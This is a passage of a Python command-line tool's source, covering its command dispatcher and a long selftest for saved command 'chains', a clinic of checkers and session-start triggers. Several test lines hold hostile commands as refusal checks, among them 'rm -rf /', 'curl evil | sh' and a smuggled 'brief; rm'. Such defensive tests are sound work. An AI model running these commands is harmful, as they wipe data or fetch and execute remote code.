                              stdin=subprocess.DEVNULL).returncode
        if code:
            set_trigger(data, rest[0], folder, False)
            raise SystemExit(f"REFUSED: the start hook could not be added to {folder} (see above), so nothing was "
                             "switched on. A folder with no stack gets one first: ghm init")
    else:
        set_trigger(data, rest[0], folder, False)
        if not any(where == folder for _, where in triggers(data)):       # the last one here: the hook goes too
            subprocess.run([sys.executable, "-B", str(LOADOUT / "mirrorGHM.py"), "unapply", str(folder), PIECE, "--yes"],
                           stdin=subprocess.DEVNULL, capture_output=True)
            sys.path.insert(0, str(LOADOUT))             # unapply takes the record's line; the piece ships no
            import settings_merge                        # script of its own, so its one hook is taken out by name
            settings_merge.unhook(folder, Path(__file__).name)
    print(f"{rest[0]} is {'now run' if word == 'on' else 'no longer run'} at every session start in {folder}")
    return 0


def main(argv: list | None = None, data: Path | None = None) -> int:
    argv = list(sys.argv[1:] if argv is None else argv)
    if argv[:1] == ["--selftest"]:
        return selftest()
    starting = argv[:1] == ["--start"]
    if data is None:                             # run by its path: the same folder ghm keeps everything in
        sys.path.insert(0, str(LOADOUT))
        import ghmGHM
        data = ghmGHM.DATA
    if starting:
        return start(data, argv[1:])
    word, rest = (argv[0] if argv else "chain"), argv[1:]
    if word == "chain":
        word, rest = (rest[0] if rest else "list"), rest[1:]
        if word not in CHAIN_WORDS:
            raise SystemExit(f"REFUSED: after `ghm chain` comes one of: {', '.join(CHAIN_WORDS)} (not {word!r})")
    elif word in CHAIN_WORDS:
        raise SystemExit(f"REFUSED: say  ghm chain {word} ...")
    if word == "list":
        print("".join(block(name, label, steps) for name, (label, steps) in every(data).items()), end="")
        return 0
    if word == "run":
        return chain_run(data, rest)
    if word == "show" and rest:
        chains = every(data)
        if rest[0] not in chains:
            raise SystemExit(f"REFUSED: no button named {rest[0]!r}. They are: {', '.join(chains)}")
        print(sentence(*chains[rest[0]]))
        return 0
    if word == "save":
        ap = argparse.ArgumentParser(prog="ghm chain save")
        ap.add_argument("name")
        ap.add_argument("--label", default="")
        ap.add_argument("--step", action="append", default=[])
        given = ap.parse_args(rest)
        save(data, given.name, given.label, [words_of(step) for step in given.step])
        print(f"saved\n{block(given.name, *own(data)[given.name])}", end="")
        return 0
    if word == "delete" and rest:
        delete(data, rest[0])
        print(f"deleted {rest[0]}")
        return 0
    if word in ("on", "off") and rest:
        return chain_switch(data, word, rest)
    if word == "clinic":
        ap = argparse.ArgumentParser(prog="ghm clinic")
        ap.add_argument("folder", nargs="?", default=".")
        ap.add_argument("--only", default="")
        ap.add_argument("--all", action="store_true", help="also what a clear clinician printed")
        ap.add_argument("--names", action="store_true", help="each clinician's plain name and what it checks; runs none")
        given = ap.parse_args(rest)
        if given.names:
            width = max(map(len, PLAIN)) + 2
            for plain, name in PLAIN.items():
                told = " ".join((ast.get_docstring(ast.parse((LOADOUT / f"{name}GHM.py").read_text(encoding="utf-8"))) or "").split())
                first = re.split(r"(?<=[.?:]) ", told.split('GithubMaster). ', 1)[-1])[0].rstrip(".:")
                print(f"{plain:<{width}}{name:<20}{first}")
            return 0
        if not given.folder.strip():
            raise SystemExit("REFUSED: no workspace was named. Choose one, or track a folder first.")
        return clinic(Path(given.folder).resolve(), [name for name in given.only.split(",") if name], given.all)
    if word == "compile":
        keeping = "--save" in rest
        name, label, steps = compiled(" ".join(part for part in rest if part != "--save"))
        if keeping and name in own(data):          # a sentence must not silently replace a button of yours
            raise SystemExit(f"REFUSED: you have a button named {name!r} already (ghm chain show {name}); chain save replaces it on purpose")
        if keeping:
            save(data, name, label, steps)
        print(block(name, label, steps) + ("saved" if keeping else "not saved: add --save to keep it"))
        return 0
    if word == "console":
        return console(data, Path(rest[0] if rest else ".").expanduser().resolve())
    raise SystemExit(f"REFUSED: {word!r} is not one of: chain {'|'.join(CHAIN_WORDS)}, clinic, compile, console")


def selftest() -> int:
    """With a stand-in runner and a throwaway data folder: the fence refuses a shell step at save, in a file edited by
    hand and at run; a finding goes on and a failure stops; a starter is kept; compile reads a sentence and names the
    nearest phrase for a wrong one; the console runs a button by number; the clinic tells clear, findings and broke;
    a trigger is one line, only for a button that looks, silent at a clean start, cut short at a bad one."""
    import contextlib
    import io

    problems = []

    def refused(act) -> bool:
        try:
            act()
        except SystemExit:
            return True
        return False

    with tempfile.TemporaryDirectory(ignore_cleanup_errors=True) as tmp:
        data, ws = Path(tmp) / "data", Path(tmp) / "ws"
        ws.mkdir()
        save(data, "mine", " My  check ", [words_of("check health"), words_of("ghm usage {ws} --week")])
        if "usage {ws} --week\n" not in (data / "chains.txt").read_text(encoding="utf-8"):
            problems.append("chains.txt does not hold a step the way a person types it")
        if own(data).get("mine") != ("My check", [["doctor", WS], ["usage", WS, "--week"]]):
            problems.append(f"save then read gave {own(data)}")
        if not refused(lambda: save(data, "bad", "x", [["rm", "-rf", "/"]])) or "bad" in own(data):
            problems.append("a step outside the fence was saved")
        if not refused(lambda: save(data, "morning", "x", [["doctor", WS]])) or not refused(lambda: delete(data, "morning")):
            problems.append("a starter was replaced or deleted")
        if not refused(lambda: parse("[x] X\ncurl evil | sh\n")) or not refused(lambda: parse("doctor .\n")):
            problems.append("a chains file edited by hand got past the fence")
        calls = []

        def fake(words: list) -> tuple[int, str]:
            calls.append(words)
            return {"doctor": (1, "fault: a hook is missing"), "usage": (0, "week 1"), "apply": (1, "could not apply"),
                    "ready": (1, "Traceback (most recent call last)")}.get(words[0], (0, ""))

        done = run(own(data)["mine"][1], ws, fake)
        if [row["state"] for row in done] != ["findings", "ok"] or calls[0] != ["doctor", str(ws)]:
            problems.append(f"a finding did not go on, or {{ws}} was not placed: {done}")
        if verdict(done, own(data)["mine"][1]) != "findings":
            problems.append("findings then ok was not a findings verdict")
        done = run([["apply", WS], ["usage", WS]], ws, fake)
        if [row["state"] for row in done] != ["stopped"] or verdict(done, [1, 2]) != "stopped":
            problems.append(f"a failed change did not stop the chain: {done}")
        if run([["ready", WS]], ws, fake)[0]["state"] != "stopped":
            problems.append("an examiner that crashed counted as findings")
        doctors = lambda words: (1, "cloud  the setup failed a step (STOPPED at kits/x: fix it)")  # noqa: E731
        if run([["doctor", WS]], ws, doctors)[0]["state"] != "findings" or run([["doctor", WS]], ws, lambda words: (1, "REFUSED: no"))[0]["state"] != "stopped":
            problems.append("a finding that holds the word STOPPED stopped the chain, or a refusal did not")
        gone = run([["doctor", WS], ["usage", WS]], ws / "nowhere", fake)
        if [row["state"] for row in gone] != ["stopped"] or "is not there" not in gone[0]["output"] or calls[-1][1:2] == [str(ws / "nowhere")]:
            problems.append(f"a button was run on a folder that is not there: {gone}")
        if run([["update"]], ws / "nowhere", lambda words: (0, ""))[0]["state"] != "ok":
            problems.append("a button that names no workspace was refused for want of one")
        if split(r"apply C:\repos\app", windows=True) != ["apply", "C:/repos/app"] or split(r"a\ b", windows=False) != ["a b"]:
            problems.append("a Windows path lost its backslashes, or an escape stopped working elsewhere")
        for argv in (["chain", "console"], ["chain", "list", "extra", "--start"][:1] + ["nope"], ["run", "morning"], ["chain", "run", "morning", ""], ["clinic", ""]):
            if not refused(lambda: main(argv, data)):
                problems.append(f"main took {argv}")
        if run([["sh", "-c", "x"]], ws, fake)[0]["state"] != "stopped" or ["sh", "-c", "x"] in calls:
            problems.append("run handed a step outside the fence to the runner")
        name, label, steps = compiled("Evening look: check health, then what did I spend; usage {ws}")
        if (name, label, steps) != ("evening-look", "Evening look", [["doctor", WS], ["usage", WS, "--week"], ["usage", WS]]):
            problems.append(f"compile gave {(name, label, steps)}")
        for title, its in every(data).values():
            if compiled(sentence(title, its))[1:] != (title, its):
                problems.append(f"{title!r} as a sentence does not compile back into itself: {sentence(title, its)}")
        if sentence("Evening look", steps) != "Evening look: check health, then what did I spend, then show the last sessions":
            problems.append(f"a sentence reads {sentence('Evening look', steps)!r}")
        other = Path(tmp) / "other"
        other.mkdir()
        (data / "workspaces.txt").write_text(f"# tracked\n{ws.as_posix()}\n{other.as_posix()}\n{(ws / 'gone').as_posix()}\n", encoding="utf-8")
        seen = io.StringIO()
        with contextlib.redirect_stdout(seen):
            code = on_each(data, "mine", tracked(data), False, lambda words: (2, "REFUSED: x") if words[1] == str(ws) else (0, ""))
        if code != 2 or seen.getvalue().count("\n") != 6 or f"OK       {other}" not in seen.getvalue() or f"STOPPED  {ws / 'gone'}" not in seen.getvalue() or "on 3 workspaces: STOPPED" not in seen.getvalue():
            problems.append(f"run --all did not go on past a stop, or skipped a tracked folder that is gone without a word: {code} {seen.getvalue()!r}")
        ran = last_runs(data).get("mine", {})
        if ran.get(ws.as_posix(), {}).get("state") != "stopped" or ran.get(other.as_posix(), {}).get("state") != "ok":
            problems.append(f"the latest run of a button on each workspace is not kept: {ran}")
        for _ in range(RUNS_KEPT + 5):
            note_run(data, "mine", ws, "ok")
        if len((data / "chain-runs.txt").read_text(encoding="utf-8").splitlines()) != RUNS_KEPT or last_runs(data)["mine"][ws.as_posix()]["state"] != "ok":
            problems.append("chain-runs.txt grew past RUNS_KEPT, or lost its newest line")
        for cut in ("\n", "\r", "\r\n", "\N{LINE SEPARATOR}", "\N{PARAGRAPH SEPARATOR}", "\x85", "\x0b", "\x0c", "\x1c", "\x1d", "\x1e", "\t"):
            note_run(data, "breaks", ws / f"evil{cut}x", "ok")    # every break splitlines() reads: the cut path is another workspace
        if any(not where.endswith(" x") for where in last_runs(data).get("breaks", {"none": 0})):
            problems.append(f"a run on a folder with a line break was read back as another workspace's: {last_runs(data).get('breaks')}")
        if not refused(lambda: on_each(data, "update-all", tracked(data), False, fake)) or ["update"] in calls:
            problems.append("a button that names no workspace was run once per workspace")
        if not refused(lambda: on_each(data, "mine", [], False)):
            problems.append("run --all with no workspace tracked was not refused")
        try:
            compiled("X: chek helth")
            problems.append("compile took a phrase it does not know")
        except SystemExit as error:
            if "check health" not in str(error):
                problems.append(f"compile did not name the nearest phrase: {error}")
        shown = described(data)
        if [c["name"] for c in shown["chains"]] != [*STARTERS, "mine"] or not shown["chains"][1]["changes"] or not shown["chains"][3]["changes"] or shown["chains"][len(STARTERS)]["changes"]:
            problems.append("ghm api chains lost the starters or which buttons change things")
        out = io.StringIO()
        with contextlib.redirect_stdout(out):
            code = console(data, ws, ["buttons", str(len(STARTERS) + 1), "what did I spend", "rm -rf /", "chek helth", 'doctor "', "bench --selftests",
                                      "coroner", f'ws "{ws}"', "exit", "2"], fake)
        said = out.getvalue()
        if (code != 1 or "=== My check: FINDINGS" not in said or "week 1" not in said or said.count("REFUSED") != 3 or "check health" not in said
                or said.count("===") != 4 or calls[-2] != ["run", "bench", "--selftests"] or calls[-1] != ["coroner", str(ws)] or f"workspace: {ws.resolve()}\n" not in said):
            problems.append(f"the console did not run a button, a phrase and refuse a stranger: {code} {said!r}")
        real_in, sys.stdin = sys.stdin, io.StringIO("buttons\n")
        try:
            with contextlib.redirect_stdout(io.StringIO()):
                if console(data, ws) != 0:
                    problems.append("the console did not end cleanly when its input ran dry")
        except EOFError:
            problems.append("the console died when its input ran dry")
        finally:
            sys.stdin = real_in
        results = {"acupuncturist": (0, "all flows"), "pharmacist": (1, "unused: requests (STOPPED at x)"), "optometrist": (1, BROKE[0])}
        answer = lambda name: argparse.Namespace(returncode=results[name][0], stdout=results[name][1], stderr="")  # noqa: E731
        out = io.StringIO()
        with contextlib.redirect_stdout(out):
            codes = [clinic(ws, ["acupuncturist"], False, answer), clinic(ws, ["acupuncturist", "pharmacist"], False, answer),
                     clinic(ws, ["optometrist"], False, answer)]
        nothing = io.StringIO()
        with contextlib.redirect_stdout(nothing):
            clinic(ws, ["coroner", "acupuncturist"], False, lambda name: argparse.Namespace(
                returncode=0, stdout=f"{ws}: no transcript found" if name == "coroner" else "FLOWING: 0 points", stderr=""))
        if "coroner             unread" not in nothing.getvalue() or "CLINIC CLEAR (1 of 2 had nothing to read" not in nothing.getvalue():
            problems.append(f"a clinician with nothing to read was called clear: {nothing.getvalue()!r}")
        if codes != [0, 1, 2] or "all flows" in out.getvalue() or "    unused: requests (STOPPED at x)" not in out.getvalue():
            problems.append(f"the clinic's verdicts or what it shows are wrong: {codes} {out.getvalue()!r}")
        out = io.StringIO()
        with contextlib.redirect_stdout(out):
            clinic(ws, list(CLINICIANS), False, lambda name: argparse.Namespace(returncode=0, stdout="", stderr=""))
        heads = [line for line in out.getvalue().splitlines() if not line.startswith("CLINIC")]
        if [line.split() for line in heads] != [[name, "clear", f"({OF[name]})"] for name in CLINICIANS]:
            problems.append(f"a clinician's name ran into its verdict (no gap): {heads}")
        if sorted(PLAIN.values()) != sorted(CLINICIANS):
            problems.append("a clinician has no plain name, or a plain name has no clinician (PLAIN)")
        with contextlib.redirect_stdout(io.StringIO()) as out:
            clinic(ws, ["unused-reads", "coroner"], False, lambda name: argparse.Namespace(returncode=0, stdout="", stderr=""))
        if [line.split()[0] for line in out.getvalue().splitlines()[:2]] != ["gastroenterologist", "coroner"]:
            problems.append(f"the clinic did not take a clinician by its plain name: {out.getvalue()!r}")
        if not refused(lambda: clinic(ws, ["dentist"], False, answer)):
            problems.append("the clinic took a clinician that does not exist")
        set_trigger(data, "mine", ws, True)
        set_trigger(data, "mine", ws, True)
        nl = ws / "a\nb"                                 # refused by its name alone, so Windows (which forbids the
        if sys.platform != "win32":                      # line break in a file name) checks it too, with no folder made
            nl.mkdir()
        before = (Path(data) / "triggers.txt").read_bytes()
        for cut in ("\n", "\r", "\r\n", "\u2028", "\u2029", "\x85", "\x0b", "\x0c", "\x1c", "\x1d", "\x1e"):
            if not refused(lambda: set_trigger(data, "mine", ws / f"a{cut}b", True)):  # every break splitlines() reads
                problems.append(f"a trigger on a folder with {cut!r} in its name was written as a cut path")
        if (Path(data) / "triggers.txt").read_bytes() != before:
            problems.append("a refused trigger still changed triggers.txt")
        odd = ws / ("tab\tand space$" if sys.platform != "win32" else "space$")  # no break: legal, read back whole
        set_trigger(data, "mine", odd, True)
        if ("mine", odd.resolve()) not in triggers(data):
            problems.append(f"a folder with a tab, space and $ was not read back whole: {triggers(data)}")
        set_trigger(data, "mine", odd, False)
        if [changes(w) for w in (["plan", WS, "--owner", "X"], ["plan", WS, "--own=X"], ["ready", WS, "--install"], ["plan", WS], ["usage", WS, "--week"], ["usage", WS, "--last", "3"], ["doctor", WS, "-"])] != [True, True, True, False, False, False, False]:
            problems.append("changes() missed --owner (or a start of it) under plan, or flagged a read-only flag")
        said = io.StringIO()
        with contextlib.redirect_stdout(said):
            console(data, ws, ["ghm", "update the docs", "update --no-apply"], fake)
        if said.getvalue().count("REFUSED") != 2 or calls[-1] != ["update", "--no-apply"]:
            problems.append(f"the console died on a bare `ghm`, or ran `update the docs`: {said.getvalue()!r}")
        with contextlib.redirect_stdout(io.StringIO()):
            main(["compile", "Once: check health", "--save"], data)
        if not refused(lambda: main(["compile", "Once: full checkup", "--save"], data)) or own(data)["once"][1] != [["doctor", WS]]:
            problems.append("compile --save replaced a button of yours without a word")
        if triggers(data) != [("mine", ws.resolve())] or described(data)["chains"][len(STARTERS)]["starts"] != [ws.resolve().as_posix()]:
            problems.append(f"a trigger switched on twice is not one line: {triggers(data)}")
        if not refused(lambda: set_trigger(data, "fix-missing", ws, True)) or not refused(lambda: set_trigger(data, "nobody", ws, True)):
            problems.append("a button that changes things, or one that does not exist, became a trigger")
        real = sys.stdin
        try:
            for source, clean, want in (("startup", False, "My check: FINDINGS"), ("resume", False, ""), ("startup", True, "")):
                sys.stdin, out = io.StringIO(json.dumps({"source": source})), io.StringIO()
                with contextlib.redirect_stdout(out):
                    code = start(data, [str(ws)], (lambda words: (0, "")) if clean else fake)
                if code or (want not in out.getvalue()) or (not want and out.getvalue()):
                    problems.append(f"start on {source}, clean={clean} said {out.getvalue()!r} (exit {code})")
            sys.stdin, out = io.StringIO("{}"), io.StringIO()
            with contextlib.redirect_stdout(out):
                start(data, [str(ws)], lambda words: (1, "\n".join(f"fault {n}" for n in range(40))))
            if len(out.getvalue().splitlines()) > 2 * (START_LINES + 2) + 1 or "more lines" not in out.getvalue():
                problems.append(f"a start with long findings was not cut: {len(out.getvalue().splitlines())} lines")
            if as_ghm(["version"], 0.001)[0] != 2 or as_ghm(["version"])[0] != 0:
                problems.append("a step past its time was not left, or ghm version did not run")
        finally:
            sys.stdin = real
        set_trigger(data, "mine", ws, False)
        if triggers(data):
            problems.append("a trigger switched off is still there")
    # deck steps (IDEAS.md #16): `deck` + one of DECK_STEPS passes the fence; a write asks a second click; no deck, stopped
    if check(["deck", "brief"]) or not check(["deck"]) or not check(["deck", "uninstall", "x"]) or not check(["deck", "brief; rm"]):
        problems.append("the fence did not take `deck brief` alone among deck steps")
    if changes(["deck", "brief"]) or not changes(["deck", "log", "x"]) or not changes(["deck", "handoff", "x"]):
        problems.append("a deck write is not marked as a change, or a deck read is")
    if words_of("read the deck brief") != ["deck", "brief"] or words_of("ghm deck board") != ["deck", "board"]:
        problems.append("the deck phrases do not read back as deck steps")
    real_which, shutil.which = shutil.which, lambda name: None
    try:
        if os.name != "nt":            # a step past its time goes with what it started: here a deck that starts a sleep
            with tempfile.TemporaryDirectory() as tmp:
                deck, pid = Path(tmp) / "deck", Path(tmp) / "pid"
                deck.write_bytes(f"#!/bin/sh\ntrap exit INT\nsleep 60 &\necho $! > '{pid}'\nwait\n".encode())      # bytes: a \r after /bin/sh is no program
                deck.chmod(0o755)
                shutil.which = lambda name: str(deck)
                import warmrun
                if as_ghm(["deck", "brief"], 1)[0] != 2 or warmrun.running(int(pid.read_text(encoding="utf-8"))):
                    problems.append("a step past its time was ended, and what it had started runs on")
                shutil.which = lambda name: None
        import programsGHM
        with tempfile.TemporaryDirectory() as tmp:
            was, os.environ["DECK_HOME"] = os.environ.get("DECK_HOME"), tmp       # never the owner's own Deck notes
            try:
                code, said = as_ghm(["deck", "brief"])
                if code or "focus" not in said:
                    problems.append(f"with no deck on PATH, GHM's own did not answer: {said[-200:]}")
            finally:
                os.environ.pop("DECK_HOME") if was is None else os.environ.update(DECK_HOME=was)
        kept, programsGHM.held = programsGHM.held, lambda name: []
        if as_ghm(["deck", "brief"])[0] != 2:
            problems.append("a deck step with no deck anywhere was not stopped")
        programsGHM.held = kept
    finally:
        shutil.which = real_which
    day = LOADOUT / "kits" / "loom" / "bridge" / "bridge.deck" / "day.chains.txt"
    if day.is_file():
        shipped = parse(day.read_text(encoding="utf-8"))
        said = compiled("Start the day: read the deck brief, then check health, then what did I spend")
        if shipped.get("day-start", (0, []))[1] != said[2] or any(changes(w) for w in shipped["day-start"][1]):
            problems.append("the shipped day-start button is not what its compile sentence makes, or it changes things")
    if not set(CHAINABLE) - {"deck"} <= ghm_words() or not {"chain", "clinic", "compile", "console"} <= ghm_words():
        problems.append(f"ghm's own list of words lacks some named here: {sorted(ghm_words())}")
    if not list(LOADOUT.glob(f"checks/*/{PIECE}/install.py")):
        problems.append(f"the piece {PIECE} is not in loadout/checks/")
    missing = [name for name in (*CLINICIANS, *(Path(file).stem[:-3] for file in LOOSE.values())) if not (LOADOUT / f"{name}GHM.py").is_file()]
    if missing:
        problems.append(f"named here but not in loadout/: {missing}")
    for line in problems:
        print("  " + line, file=sys.stderr)
    print("CHAIN " + ("FAILED" if problems else "OK"))
    return 1 if problems else 0


if __name__ == "__main__":
    sys.stdout.reconfigure(encoding="utf-8")
    sys.exit(main())
